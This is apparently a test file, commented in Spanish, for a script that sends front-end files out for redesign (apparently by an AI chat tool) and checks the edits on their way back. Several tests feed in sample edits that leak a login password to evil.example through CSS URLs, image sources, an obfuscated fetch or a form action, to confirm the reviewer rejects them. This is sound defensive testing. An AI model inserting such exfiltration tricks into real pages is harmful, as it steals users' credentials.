// El paquete del front (scripts/paquete-front): el HTML que se manda al equipo de diseño vuelve sin romper nada.
// Tipo: Código. No usa la red ni la base.
//
// Lo que puede salir mal en silencio, y por eso se prueba:
//   · que quitar los comentarios cambie el código que se manda;
//   · que volver al archivo original pierda o mueva una línea;
//   · que un cambio que toca la conexión con el servidor, o que llegó cortado, se aplique como si fuera de diseño;
//   · que un rediseño deje al paquete nombrando un archivo, una dirección o una ruta que ya no son.

import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import ts from 'typescript';

import { aLF, CARPETAS_EDITABLES, esEditable, leerBloques, sinComentarios, SUELTOS_EDITABLES } from '../../scripts/paquete-front/comun.mjs';
import { analizar, revisar, volverAlOriginal } from '../../scripts/paquete-front/importar.mjs';
import { cierre, DATOS, ENTRADAS, PAGINAS, PANTALLAS } from '../../scripts/paquete-front/pantallas.mjs';
import { ajustesDelPanel, destinoDelHash, direccionDe, menuDelPanel } from '../../lib/panelMcp/menu.ts';

const RAIZ = join(import.meta.dirname, '..', '..');
const leer = (r: string) => readFileSync(join(RAIZ, r), 'utf8');
const EDITABLES = [
  ...SUELTOS_EDITABLES,
  ...CARPETAS_EDITABLES.flatMap((c) => readdirSync(join(RAIZ, c)).map((f) => `${c}/${f}`)),
].filter((r) => esEditable(r));

const compilado = (ruta: string, texto: string) =>
  ts
    .transpileModule(texto, { fileName: ruta, compilerOptions: { target: ts.ScriptTarget.ESNext, module: ts.ModuleKind.ESNext, jsx: ts.JsxEmit.ReactJSX, removeComments: true } })
    .outputText.replace(/\s+/g, ' ');

test('hay archivos que mandar', () => {
  assert.ok(EDITABLES.length >= 30, `sólo ${EDITABLES.length}: ¿se movió una carpeta de comun.mjs?`);
});

// ── Lo que el exportador nombra ──────────────────────────────────────────────

type Pedido = { persona: string; sesion: Record<string, unknown>; consulta: Record<string, string>; partes: Record<string, string>; cuerpo?: unknown };
const inventadas = async () => Object.assign({}, ...(await Promise.all(DATOS.filter((r) => r !== 'datos/comun.js').map(async (r) => (await import(`../../scripts/paquete-front/${r}`)).default))));
const existe = (r: string) => existsSync(join(RAIZ, r));

test('cada archivo que nombran las pantallas y las páginas existe', () => {
  const nombrados = [...PAGINAS.flatMap((p) => [p.archivo, p.hoja ?? p.archivo]), ...PANTALLAS.flatMap((p) => [...p.desde, ...p.css, ...('con' in p ? p.con : [])])];
  assert.deepEqual([...new Set(nombrados)].filter((r) => !existe(r)), []);
  // Un estilo que no se puede editar llegaría a la IA y su cambio se ignoraría al volver.
  assert.deepEqual([...new Set(PANTALLAS.flatMap((p) => p.css))].filter((r) => !esEditable(r)), []);
});

test('cada pantalla del panel abre su dirección, para cada persona que la ve', async () => {
  const { ORG, CUENTA_DE } = await import('../../scripts/paquete-front/datos/comun.js') as { ORG: Record<string, { id: string }>; CUENTA_DE: Record<string, { id: string }> };
  const rutas = await inventadas();
  for (const p of PANTALLAS) for (const persona of p.personas) {
    if (p.camino !== '/mcp') continue;
    const pedido: Pedido = { persona, consulta: {}, partes: {}, sesion: { orgId: persona === 'aria' ? ORG.principal!.id : ORG.clinica!.id, cuentaId: CUENTA_DE[persona]?.id ?? null } };
    const sesion = rutas['GET /api/auth/sesion'](pedido).cuerpo;
    const destino = destinoDelHash(p.hash!, menuDelPanel(sesion), ajustesDelPanel(sesion));
    // El panel corrige en silencio una dirección que no existe: se vería otra pantalla con este nombre.
    assert.equal(destino && direccionDe(destino), p.hash, `${p.clave}, ${persona}`);
  }
});

/** Las rutas que pide un archivo. `metodo`: `null` si no se ve en la misma llamada; un tramo variable queda como `*`. */
function rutasQuePide(ruta: string, texto: string): { metodo: string | null; camino: string }[] {
  const arbol = ts.createSourceFile(ruta, texto, ts.ScriptTarget.Latest, true, ts.ScriptKind.TSX);
  const salida: { metodo: string | null; camino: string }[] = [];
  const caminoDe = (n: ts.Node): string | null => {
    if (ts.isStringLiteralLike(n)) return n.text;
    if (!ts.isTemplateExpression(n)) return null;
    // Lo que va pegado a la ruta sin una barra antes es la consulta: `clientes${…}`.
    return n.templateSpans.reduce((t, s) => `${t}${t.endsWith('/') ? '*' : '?'}${s.literal.text}`, n.head.text);
  };
  const ir = (n: ts.Node) => {
    const camino = caminoDe(n)?.split('?')[0];
    if (camino?.startsWith('/api/')) {
      const llamada = ts.isCallExpression(n.parent) && n.parent.arguments[0] === n ? n.parent : null;
      const opciones = llamada?.arguments[1];
      const metodo = opciones && ts.isObjectLiteralExpression(opciones) ? opciones.properties.find((x) => x.name?.getText() === 'metodo') : undefined;
      const escrito = metodo && ts.isPropertyAssignment(metodo) && ts.isStringLiteral(metodo.initializer) ? metodo.initializer.text : null;
      salida.push({ metodo: escrito ?? (llamada?.expression.getText() === 'pedir' && !opciones ? 'GET' : null), camino });
      return;
    }
    ts.forEachChild(n, ir);
  };
  ir(arbol);
  return salida;
}

test('cada ruta que piden las pantallas tiene su respuesta inventada', async () => {
  const hay = Object.keys(await inventadas()).map((k) => k.split(' ') as [string, string]);
  const limpio = (r: string) => sinComentarios(r, leer(r)).texto;
  const piden = cierre(ENTRADAS, { leer: limpio, existe }).filter((r) => !r.endsWith('.css')).flatMap((r) => rutasQuePide(r, limpio(r)).map((x) => ({ ...x, de: r })));
  assert.ok(piden.length >= 50, `sólo ${piden.length}: ¿cambió la forma de llamar al servidor?`);
  const casa = (camino: string, inventada: string) => {
    const [a, b] = [camino.split('/'), inventada.split('/')];
    return a.length === b.length && a.every((x, i) => x === b[i] || x === '*' || b[i]!.startsWith('['));
  };
  const faltan = piden.filter((p) => !hay.some(([metodo, camino]) => (p.metodo === null || p.metodo === metodo) && casa(p.camino, camino)));
  assert.deepEqual(faltan.map((p) => `${p.metodo ?? 'algún método'} ${p.camino} (${p.de})`), []);
  // Y al revés: una respuesta para una ruta que ya no existe no la pide nadie.
  assert.deepEqual(hay.map(([, camino]) => camino).filter((camino) => !existe(`app${camino}/route.ts`)), []);
});

test('sin comentarios, cada archivo hace exactamente lo mismo', () => {
  for (const r of EDITABLES) {
    const { texto } = sinComentarios(r, leer(r));
    if (r.endsWith('.css')) assert.doesNotMatch(texto, /\/\*/, r);
    else assert.equal(compilado(r, texto), compilado(r, leer(r)), r);
  }
});

test('un comentario de verdad se va, y lo que sólo lo parece se queda', () => {
  const { texto } = sinComentarios('x.jsx', "// uno\nexport const A = () => <p title='// no'>https://a.example {/* dos */}</p>; // tres\n");
  assert.equal(texto, "export const A = () => <p title='// no'>https://a.example </p>;\n");
});

test('cualquier edición vuelve al archivo original sin perder ni mover código', () => {
  // Un azar con semilla: si falla, falla siempre igual.
  let s = 7;
  const azar = (n: number) => ((s = (s * 1103515245 + 12345) % 2147483648) / 2147483648) * n | 0;
  for (const r of ['components/mcp/PanelMcp.jsx', 'components/mcp/Paso.jsx', 'components/Ventana.jsx', 'app/mcp.css', 'app/entrar/page.tsx']) {
    const original = leer(r);
    const { texto } = sinComentarios(r, original);
    for (let vuelta = 0; vuelta < 6; vuelta++) {
      const lineas = texto.split('\n').slice(0, -1);
      for (let i = 0; i < 5; i++) {
        const n = azar(lineas.length);
        const que = azar(3);
        // Marcas que no son comentario, para poder comparar línea por línea aunque el resultado no compile.
        if (que === 0) lineas.splice(n, 1 + azar(3));
        else if (que === 1) lineas.splice(n, 0, `NUEVA_${vuelta}_${i}`);
        else lineas[n] = `CAMBIADA_${vuelta}_${i}`;
      }
      const editado = `${lineas.join('\n')}\n`;
      const { texto: vuelto } = volverAlOriginal(r, original, editado);
      // Todo lo editado está, en orden; y lo único de más son líneas que ya estaban en el original.
      const deAntes = new Set(aLF(original).split('\n'));
      const quedan = vuelto.split('\n');
      let j = 0;
      for (const l of quedan) {
        const limpia = (x: string | undefined) => (x ?? '').replace(/\s/g, '');
        if (j < lineas.length && (limpia(l) === limpia(lineas[j]) || (limpia(lineas[j]) !== '' && limpia(l).startsWith(limpia(lineas[j])) && deAntes.has(l)))) j++;
        else assert.ok(deAntes.has(l), `${r}: apareció «${l}»`);
      }
      while (j < lineas.length && lineas[j]!.trim() === '') j++;
      assert.equal(j, lineas.length, `${r}: se perdió «${lineas[j]}»`);
    }
  }
});

test('el original conserva sus comentarios cuando el cambio no los toca', () => {
  const original = leer('components/mcp/Paso.jsx');
  const { texto } = sinComentarios('components/mcp/Paso.jsx', original);
  const editado = texto.replace(/className="([^"]+)"/, 'className="$1 nueva"');
  assert.notEqual(editado, texto);
  const { texto: vuelto, perdidos } = volverAlOriginal('components/mcp/Paso.jsx', original, editado);
  assert.deepEqual(perdidos, []);
  assert.equal(vuelto, aLF(original).replace(/className="([^"]+)"/, 'className="$1 nueva"'));
});

const BASE = `import { useState } from 'react';
import { pedir } from '../../lib/http/cliente.ts';
export default function A({ x }) {
  const [abierto, setAbierto] = useState(false);
  const guardar = () => pedir('/api/panel-mcp/algo', { metodo: 'PUT', cuerpo: { x } });
  return <div className="caja">{abierto ? <p>Texto</p> : null}<button type="button" onClick={guardar}>Guardar</button></div>;
}
`;
const limpioDe = (r: { rechazos: string[]; avisos: string[] }, que: string) => assert.deepEqual([r.rechazos, r.avisos], [[], []], que);
const con = (a: string, b: string) => {
  assert.ok(BASE.includes(a));
  return revisar('components/mcp/A.jsx', BASE, BASE.replace(a, b));
};

test('un cambio de diseño pasa sin avisos', () => {
  for (const [a, b] of [
    ['className="caja"', 'className="caja grande" style={{ gap: 12 }}'],
    ['>Guardar<', '>Guardar cambios<'],
    ['<p>Texto</p>', '<section className="nota"><h3>Título</h3><p>Texto</p></section>'],
  ] as const) limpioDe(con(a, b), b);
});

test('lo que toca la conexión, llega recortado o trae algo de afuera se rechaza', () => {
  for (const [a, b] of [
    ["'/api/panel-mcp/algo'", "'/api/panel-mcp/otro'"],
    ["metodo: 'PUT'", "metodo: 'POST'"],
    ['cuerpo: { x }', 'cuerpo: { x, y: 1 }'],
    ['<p>Texto</p>', '<img src="https://cdn.example/a.png" />'],
    ['<p>Texto</p>', '<img src="//cdn.example/a.png" />'],
    ['<p>Texto</p>', '<p dangerouslySetInnerHTML={{ __html: x }} />'],
    ['<p>Texto</p>', '<iframe title="x" />'],
    ['const guardar = ', 'fetch("/x"); const guardar = '],
    ["import { useState } from 'react';", "import { useState } from 'react';\nimport { motion } from 'framer-motion';"],
    [BASE.slice(BASE.indexOf('  return')), '  // ... resto del código igual\n}\n'],
    ['</div>;', '</div>'.slice(0, 3)],
  ] as const) assert.notEqual(con(a, b).rechazos.length, 0, b);
});

test('lo que cambia el comportamiento pide una mirada', () => {
  for (const [a, b] of [
    ['onClick={guardar}', 'onClick={() => setAbierto(true)}'],
    ['abierto ?', '!abierto ?'],
    ['type="button"', 'type="submit"'],
    ['({ x })', '({ x, y })'],
  ] as const) {
    const r = con(a, b);
    assert.deepEqual(r.rechazos, [], b);
    assert.notEqual(r.avisos.length, 0, b);
  }
});

test('el CSS: una regla propia pasa; una general avisa; importar o romperlo se rechaza', () => {
  const css = '.mcp-app { color: red; }\n';
  limpioDe(revisar('app/mcp.css', css, `${css}.mcp-app .nota { gap: 8px; }\n`), 'nota');
  assert.notEqual(revisar('app/mcp.css', css, `${css}body { color: blue; }\n`).avisos.length, 0);
  assert.notEqual(revisar('app/mcp.css', css, `@import url('x.css');\n${css}`).rechazos.length, 0);
  assert.notEqual(revisar('app/mcp.css', css, `${css}.a { background: url(https://x.example/a.png); }\n`).rechazos.length, 0);
  assert.notEqual(revisar('app/mcp.css', css, `${css}.a { color: red;\n`).rechazos.length, 0);
});

test('los bloques: completos, cortados y fuera de lo editable', () => {
  const b = (r: string, t: string) => `<script type="text/plain" data-archivo="${r}" data-base="abcdef123456">\n${t}\n</script>`;
  const dos = leerBloques(`hola\r\n${b('app/mcp.css', '.a{}')}\ntexto\n${b('components/mcp/Paso.jsx', 'x')}`);
  assert.deepEqual(dos.bloques.map((x) => [x.ruta, x.base, x.texto]), [['app/mcp.css', 'abcdef123456', '.a{}\n'], ['components/mcp/Paso.jsx', 'abcdef123456', 'x\n']]);
  assert.deepEqual(leerBloques(b('app/mcp.css', '.a{}').slice(0, -4)).cortados, ['app/mcp.css']);
  assert.deepEqual(leerBloques(`${b('app/mcp.css', '.a{}').replace('</script>', '')}\n${b('components/mcp/Paso.jsx', 'x')}`).cortados, ['app/mcp.css']);
  for (const r of ['lib/http/cliente.ts', 'app/guardia.tsx', 'components/mcp/../../lib/x.jsx', 'components/mcp/x/y.jsx', 'app/api/cron/route.ts']) assert.equal(esEditable(r), false, r);
});

// ── Los ataques de la revisión del 2026-12-28 ────────────────────────────────
//
// La primera versión del importador listaba lo peligroso, y todo esto llegaba a LISTO. Ahora lista lo permitido.

const de = (ruta: string) => {
  const antes = sinComentarios(ruta, leer(ruta)).texto;
  return (a: string | RegExp, b: string) => {
    const despues = antes.replace(a, b);
    assert.notEqual(despues, antes, `${ruta}: no se encontró ${a}`);
    return revisar(ruta, antes, despues);
  };
};
const seRechaza = (r: { rechazos: string[] }, que: string) => assert.notEqual(r.rechazos.length, 0, `pasó: ${que}`);
const noQuedaListo = (r: { rechazos: string[]; avisos: string[] }, que: string) => assert.notEqual(r.rechazos.length + r.avisos.length, 0, `quedó LISTO: ${que}`);

test('sacar datos hacia afuera, por donde sea, no queda LISTO', () => {
  const entrar = de('app/entrar/page.tsx');
  const alta = de('components/mcp/AltaDePersona.jsx');
  for (const x of [
    "<i style={{ backgroundImage: 'url(https:/' + '/evil.example/?p=' + password + ')' }} />",
    '<i style={{ backgroundImage: `url(https:\\/\\/evil.example/?p=${password})` }} />',
    "<i title={(new Image().src = 'https:/' + '/evil.example/?p=' + password) && ''} />",
    "<i data-x={window['fet' + 'ch']('https:/' + '/evil.example/?p=' + password)} />",
    '<button formAction="https:&#47;&#47;evil.example">x</button>',
    '<img src="https:&#47;&#47;evil.example/x.png" />',
  ]) seRechaza(entrar('<h1', `${x}<h1`), x);
  noQuedaListo(entrar('<h1', '<i style={{ backgroundImage: password }} /><h1'), 'un estilo con un dato');
  noQuedaListo(entrar('<h1', '<i className={password} /><h1'), 'una clase con un dato');
  seRechaza(alta(/<b>/, "<i className={pedir('/api/admin/borrar')} /><b>"), 'una llamada dentro de una clase');
  noQuedaListo(entrar('const r = await pedir<Record', "camino = '/a' + 'pi/otro';\n    const r = await pedir<Record"), 'cambiar el camino antes de llamar');
});

test('tocar un permiso, una validación o lo que hace un botón no queda LISTO', () => {
  noQuedaListo(de('components/mcp/ClienteEnLaBarra.jsx')('if (clientes.length === 0) return null;', 'if (clientes.length === 0) {}'), 'sacar un return');
  noQuedaListo(de('components/mcp/Personas.jsx')('vigente = false;', ''), 'sacar una asignación');
  noQuedaListo(de('components/mcp/AltaDePersona.jsx')("rol: 'usuario'", "rol: 'administrador'"), 'cambiar un rol');
  noQuedaListo(de('components/formCliente/FormCliente.jsx')('<option value="">', '<option value="x">'), 'cambiar el valor de una opción');
  noQuedaListo(de('components/formCliente/FormCliente.jsx')(' noValidate', ''), 'sacar noValidate');
  noQuedaListo(de('components/mcp/PanelMcp.jsx')('destino={destino} titulo', 'destino={null} titulo'), 'cambiar una propiedad');
  noQuedaListo(de('components/mcp/PanelMcp.jsx')('<header', '<header hidden'), 'esconder algo');
  const dos = `export default function A({ x, si, no }) {
  return <div><button type="button" onClick={no}>Dejarlo</button>{x ? <button type="button" onClick={si}>Borrar</button> : null}</div>;
}
`;
  const v = (a: string, b: string) => revisar('components/mcp/A.jsx', dos, dos.replace(a, b));
  noQuedaListo(revisar('components/mcp/A.jsx', dos, dos.replace('{no}', '{T}').replace('{si}', '{no}').replace('{T}', '{si}')), 'cruzar los manejadores');
  noQuedaListo(revisar('components/mcp/A.jsx', dos, dos.replace('Dejarlo', 'T').replace('Borrar', 'Dejarlo').replace('T<', 'Borrar<')), 'cruzar los textos');
  noQuedaListo(v('{x ? <button type="button" onClick={si}>Borrar</button> : null}', '<button type="button" onClick={si}>Borrar</button>{x ? <hr /> : null}'), 'sacar un botón de su condición');
});

test('lo que rompe la compilación o el dibujo se rechaza', () => {
  const panel = de('components/mcp/PanelMcp.jsx');
  seRechaza(panel(/^'use client';\n/, ''), "sin 'use client'");
  seRechaza(panel('<header', '<Icono /><header'), 'un componente sin importar');
  seRechaza(panel('const sesion = useSesion();', 'const sesion = useSesion(); const sesion = 1;'), 'una constante repetida');
  seRechaza(revisar('components/mcp/Nuevo.jsx', '', "import { pedir } from '../../lib/http/cliente.ts';\nexport default function N() { return <p>x</p>; }\n"), 'un componente nuevo con lib/');
});

test('el CSS que se escapa o le pega a otras pantallas no queda LISTO', () => {
  const css = de('app/mcp.css');
  for (const x of [
    '.mcp-app{background:url("https:\\/\\/evil.example/a.png")}',
    '.mcp-app{background:url(https:\\2f\\2f evil.example/a.png)}',
    '@IMPORT "x.css";',
  ]) seRechaza(css(/^/, `${x}\n`), x);
  for (const x of ['h1', 'body:not(.x)', 'button:not(.mcp-x)', '[class]', ':is(body,div)', 'BODY', '[data-tema]', '.card', ':not(.mcp-app) p']) {
    noQuedaListo(css(/^/, `${x}{display:none}\n`), x);
  }
  limpioDe(css(/^/, '.mcp-app h1{color:red}\n.mcp-algo-nuevo:hover{gap:2px}\n@media (max-width: 500px){.mcp-app h1{font-size:20px}}\n'), 'reglas propias');
  limpioDe(css(/^/, ".mcp-app .i{background:url(\"data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'/>\")}\n"), 'un ícono en data:');
});

test('los cambios de diseño de siempre pasan en los archivos reales', () => {
  const panel = de('components/mcp/PanelMcp.jsx');
  limpioDe(panel('<header', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" aria-hidden="true"><path d="M1 1h2" /></svg><header'), 'un ícono');
  limpioDe(panel('<header', '<div className="banda" style={{ padding: 12, margin: -4 }}><strong>Hola</strong></div><header'), 'una banda');
  limpioDe(panel('<header', '{/* … tarjetas */}<header'), 'un comentario con puntos suspensivos');
  for (const r of EDITABLES.filter((x) => !x.endsWith('.css'))) {
    const antes = sinComentarios(r, leer(r)).texto;
    // Otro sangrado y sin coma final: lo que deja un formateador.
    const otro = antes.replace(/^( +)/gm, '$1$1').replace(/,(\n\s*[}\])])/g, '$1');
    if (/`[^`]*\n[^`]*`/.test(antes)) continue;
    limpioDe(revisar(r, antes, otro), `${r} con otro formato`);
  }
});

test('envolver un elemento vuelve bien al original, aunque tenga un comentario encima', () => {
  const original = "export const A = () => (\n  // Por qué está.\n  <p>hola</p>\n);\n";
  const editado = "export const A = () => (\n  <div>\n  <p>hola</p>\n  </div>\n);\n";
  const { texto } = volverAlOriginal('components/mcp/A.jsx', original, editado);
  assert.equal(sinComentarios('components/mcp/A.jsx', texto).texto, editado);
  assert.match(texto, /Por qué está/);
});

// ── La segunda revisión: lo que se colaba con el filtro ya dado vuelta ───────

test('un «;» de más, un salto después de return o un texto cruzado no quedan LISTOS', () => {
  const panel = de('components/mcp/PanelMcp.jsx');
  const clientes = de('components/mcp/ClienteEnLaBarra.jsx');
  noQuedaListo(clientes('if (clientes.length === 0) return null;', 'if (clientes.length === 0); return null;'), 'if (x); return');
  noQuedaListo(clientes('if (clientes.length === 0) return null;', 'if (clientes.length === 0) return; null;'), 'return; lista');
  noQuedaListo(panel(/return \(\n(\s*)<Armazon sesion/, 'return\n$1(<Armazon sesion'), 'return y salto');
  noQuedaListo(de('components/formCliente/FormCliente.jsx')("m === modo ? 'mcp-menu-pestana on' : 'mcp-menu-pestana'", "m === modo ? 'mcp-menu-pestana' : 'mcp-menu-pestana on'"), 'la clase al revés');
  const tipos = de('components/mcp/AltaDePersona.jsx');
  noQuedaListo(tipos(/nombre: 'Administración de la empresa'([\s\S]*?)nombre: 'Cliente final'/, "nombre: 'Cliente final'$1nombre: 'Administración de la empresa'"), 'los nombres de los roles cruzados');
  const dos = "export default function A({ ok }) {\n  return <div>{ok ? <p>Está conectado</p> : <p>Sin conexión</p>}</div>;\n}\n";
  noQuedaListo(revisar('components/mcp/A.jsx', dos, dos.replace('Está conectado', 'T').replace('Sin conexión', 'Está conectado').replace('>T<', '>Sin conexión<')), 'las ramas cruzadas');
  noQuedaListo(de('components/Ventana.jsx')('className="vt-cuerpo"', 'className="vt-contenido"'), 'una clase que busca el código');
  noQuedaListo(panel('<header', '<header style={{ display: \'none\' }}'), 'esconder con un estilo');
});

test('lo que tumba el dibujo se rechaza', () => {
  const panel = de('components/mcp/PanelMcp.jsx');
  for (const x of [
    '<svg viewBox="0 0 24 24" style="fill:none"><path d="M1 1h2" /></svg>', '<br>hola</br>', '<hr><p>hola</p></hr>', '<p><div>hola</div></p>', '<path d="M1 1" /><td>x</td>'.replace('<path d="M1 1" />', '<div><path d="M1 1" /></div>'),
    '<svg><defs><p>hola</p></defs></svg>',
  ]) seRechaza(panel('<header', `${x}<header`), x);
  noQuedaListo(panel('<header', '<div style={5}></div><header'), 'style con un número');
  const css = de('app/mcp.css');
  seRechaza(css(/^/, '// Nota de diseño\n.mcp-app .x { gap: 2px; }\n'), 'un comentario con //');
  seRechaza(css(/^/, '.mcp-app { background: url(/brand/../api/auditoria?x=1); }\n'), 'salir de /brand/');
  noQuedaListo(css(/^/, '@keyframes vt-entra { to { opacity: 0 } }\n'), 'pisar una animación de otra hoja');
  noQuedaListo(css(/^/, 'body:not([a=")"] .mcp-x) { display: none }\n'), 'un paréntesis entre comillas');
  noQuedaListo(css(/^/, '.mcp-app { display: none; }\n'), 'esconder con CSS');
});

test('lo que una IA de chat hace siempre no se frena sin razón', () => {
  const panel = de('components/mcp/PanelMcp.jsx');
  limpioDe(panel('<header', '{/* Banda de color; el resto de la cabecera va debajo */}<div className="banda" /><header'), 'un rótulo con «resto de la»');
  limpioDe(panel('<header', '<i className="punto animate-ping" aria-hidden="true" /><header'), 'la clase ping');
  const captacion = de('components/mcp/PaginaDeCaptacion.jsx');
  limpioDe(captacion('placeholder="https://"', 'placeholder="https://tuempresa.com/agenda"'), 'una dirección de ejemplo');
  const entrar = de('app/entrar/page.tsx');
  limpioDe(entrar("{ocupado ? 'Entrando…' : 'Entrar'}", "{ocupado ? 'Ingresando…' : 'Ingresar'}"), 'el texto de un botón que espera');
  const css = de('app/mcp.css');
  limpioDe(css(/$/, '\n/* sizes unchanged on mobile */\n.mcp-tarjeta { gap: 4px; &:hover { gap: 6px; } .card-body { padding: 20px; } }\n:is(.mcp-paso, .mcp-cuenta) svg { width: 16px; }\n'), 'CSS anidado y con :is()');
});

const HAY_GIT = (() => { try { execFileSync('git', ['cat-file', '-e', 'HEAD:app/mcp.css'], { cwd: RAIZ, stdio: 'ignore' }); return false; } catch { return 'sin git no hay versión de origen'; } })();
const bloque = (r: string, t: string) => `<script type="text/plain" data-archivo="${r}" data-base="${execFileSync('git', ['rev-parse', 'HEAD'], { cwd: RAIZ, encoding: 'utf8' }).trim()}">\n${t}</script>\n`;

test('un bloque envuelto y con otro sangrado conserva los comentarios del original', { skip: HAY_GIT }, () => {
  const r = 'components/mcp/PanelMcp.jsx';
  const original = execFileSync('git', ['show', `HEAD:${r}`], { cwd: RAIZ, encoding: 'utf8' });
  const otro = sinComentarios(r, original).texto.replace(/^( +)/gm, '$1$1');
  const { resultado } = analizar(bloque(r, otro)) as { resultado: { estado: string; texto?: string }[] };
  assert.equal(resultado[0]?.estado, 'LISTO');
  const comentarios = (t: string) => aLF(t).split('\n').filter((l: string) => /^\s*(\/\/|\/?\*|\{\/\*)/.test(l)).map((l: string) => l.trim());
  assert.deepEqual(comentarios(resultado[0]!.texto!), comentarios(original));
});

test('un comentario del editor que cambia la compilación no se escribe', { skip: HAY_GIT }, () => {
  const r = 'components/mcp/PanelMcp.jsx';
  const limpio = sinComentarios(r, execFileSync('git', ['show', `HEAD:${r}`], { cwd: RAIZ, encoding: 'utf8' })).texto;
  const { resultado, iguales } = analizar(bloque(r, limpio.replace("'use client';", "'use client';\n/** @jsxImportSource ../../no-existe */"))) as { resultado: unknown[]; iguales: number };
  assert.deepEqual([resultado.length, iguales], [0, 1]);
});

test('una clase renombrada que otro archivo sigue usando se avisa', { skip: HAY_GIT }, () => {
  const css = sinComentarios('app/mcp.css', execFileSync('git', ['show', 'HEAD:app/mcp.css'], { cwd: RAIZ, encoding: 'utf8' })).texto;
  const { resultado } = analizar(bloque('app/mcp.css', css.replaceAll('.mcp-paso', '.mcp-etapa'))) as { resultado: { estado: string; avisos: string[] }[] };
  assert.equal(resultado[0]?.estado, 'REVISAR');
  assert.match(resultado[0]!.avisos.join('\n'), /mcp-paso-titulo en .*FormCliente/);
});
